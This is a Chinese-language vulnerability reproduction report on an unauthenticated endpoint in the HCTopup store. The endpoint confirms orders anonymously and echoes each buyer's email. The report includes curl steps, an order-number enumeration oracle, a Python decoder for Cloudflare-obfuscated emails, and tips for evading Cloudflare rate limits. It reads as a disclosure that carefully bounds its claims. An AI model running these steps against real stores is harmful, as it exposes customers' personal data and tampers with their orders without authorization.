# HCTopup 商城 GET /dg/checked_success/{订单号}：零鉴权替任意订单完成「邮箱确认」并回显收件邮箱

## 一句话
`GET /dg/checked_success/{order_number}` 是站方「订单确认邮件」里给客户的交付前置按钮，但**完全无鉴权、无会话绑定、无订单归属校验**：不带任何 Cookie 的匿名请求即 HTTP 200 并渲染 `Email Confirmed Successfully`（等于替该订单执行了交付前必做的邮箱确认动作），并把该订单的收件邮箱以 Cloudflare `data-cfemail` 形式明文回显（首字节 XOR 即可解出）。不存在的订单号返回 HTTP 500，构成订单号存在性 oracle（订单号格式 `YYYYMMDD` + 5 位数字，可枚举）。

## 前置条件
- 零账号、零 Cookie、零 Token。
- 一个**真实存在**的订单号，格式 `YYYYMMDD` + 5 位数字。来源：站方发出的 Order Confirmation Email 里 "Confirm Email & Get Your CDKEY" 按钮链接，或客服/截图/Referer 等。
- 直连（`curl --noproxy '*'`），UA 用普通浏览器 UA 以免被 Cloudflare 拦。

## 复现步骤

### 0) 获取订单号（正常业务路径）
在站内下一单（或已有订单），收件箱收到 "Order Confirmation Email"，正文含：
```
Confirm Email & Get Your CDKEY [https://store.<TARGET>/dg/checked_success/<ORDER>]
```

### 1) 负控：不存在的订单号
```bash
T=https://store.<TARGET>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -4 --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$T/dg/checked_success/1999010199999"
# 期望 HTTP/2 500 / ~6636B，正文 <title>Server Error</title>（Laravel 通用错误页）
```

### 2) 核心：零 Cookie 完成确认
```bash
curl -sS -4 --noproxy '*' -A "$UA" -D hdr.txt \
  "$T/dg/checked_success/<真实订单号>" -o dg_anon.html -w '%{http_code} %{size_download}\n'
# 期望 HTTP/2 200 / ~130303B
grep -o 'Email Confirmed Successfully' dg_anon.html
grep -o 'data-cfemail="[0-9a-f]*"' dg_anon.html
```
响应头会新发 `XSRF-TOKEN` / 会话 Cookie —— 说明本次请求本来就没有身份，是服务端给它新建的匿名会话，而不是靠已有会话通过。

### 3) 解出收件邮箱（真实 PII，非占位）
`data-cfemail` 的首字节是 XOR key，后续每字节与 key 异或即得明文：
```bash
python3 - <<'EOF'
import re
h = re.search(r'data-cfemail="([0-9a-f]+)"', open('dg_anon.html').read()).group(1)
b = bytes.fromhex(h); k = b[0]
print(bytes(c ^ k for c in b[1:]).decode())
EOF
# → <收件邮箱明文>，应与步骤 0 订单确认邮件的收件人一致
```

### 4) 可复现性：换另一个真实订单号
同一匿名方式对第二个真实订单号访问，同样 200 + `Email Confirmed Successfully` + 回显该单收件邮箱。

### 5) 路由面排除（可选）
`/dg`、`/dg/`、`/dg/checked_success`、`/dg/checked_success/`、`/dg/resend/{n}`、`/dg/checked/{n}`、`/dg/send_cdkey/{n}`、`/dg/cdkey/{n}`、`/dg/get_cdkey/{n}` 全部 404 / 548B（nginx 原生 404）—— 只有 `/dg/checked_success/{订单号}` 一个交付端点存活。

## 判据表
| 响应 | 语义 |
|---|---|
| 200 + `Email Confirmed Successfully` + `data-cfemail` | 匿名确认成功 + PII 回显，缺陷成立 |
| 500 + Laravel `Server Error` 页 | 订单号不存在（oracle 的负分支） |
| 404 / 548B `nginx` | 路径不对 / 路由不存在 |
| 403 + Cloudflare 挑战页 | 被边缘层拦：换浏览器 UA / 降频 / 换出口 |
| 200 且随机订单号也成功 | 统一响应层/演示环境，不要下结论 |

**成立三条件**：① 真实单号由**零 Cookie** 请求返回 200 且含确认成功文案；② 不存在的单号走另一条路径（500/404），证明按单号取单；③ 回显的 cfemail 解码后等于该订单真实收件邮箱（与站方邮件收件人比对）。

## 失败常见原因
- **500**：订单号不存在或格式错（必须 `YYYYMMDD`+5 位数字且真实存在）。
- **404**：路径写错（必须是 `/dg/checked_success/<单号>`，不是 `/dg/checked/...`）。
- **403 / 挑战页**：Cloudflare 风控，加真实浏览器 UA、降频、换出口 IP。
- **200 但无 cfemail**：该站点部署版本不同 / 已加登录校验（方向关闭）。
- 带不带登录 Cookie 结果一致是**预期**——端点本就不看会话，这本身就是缺陷证据。

## 影响与边界（别夸大）
- 已实测：① 匿名即可替某订单执行「邮箱确认」（站方邮件明确说确认后 CDKEY 会立即投递）；② 只要知道订单号就能读到该订单收件邮箱明文（PII）；③ 不存在单号 500 / 存在单号 200，构成订单号存在性 oracle，且订单号可预测（日期 + 5 位）。
- **未实测跨账号**：本次仅用自有账号的 5 个真实订单号；「替他人订单确认 / 读他人邮箱」是按代码行为推断（端点无会话绑定、只按路径单号取单），未持有他人订单号做跨账号直测。若要主张跨用户，必须补一条他人订单号的实测。
- **未取得 CDKEY 明文**：确认成功页只写「正在投递」，实测 90 分钟内邮箱未收到码。
- **未证实订单状态推进**：单变量对照（Paid 订单访问 dg 后 3 秒复测仍为 Paid），不主张访问该端点会推进订单状态。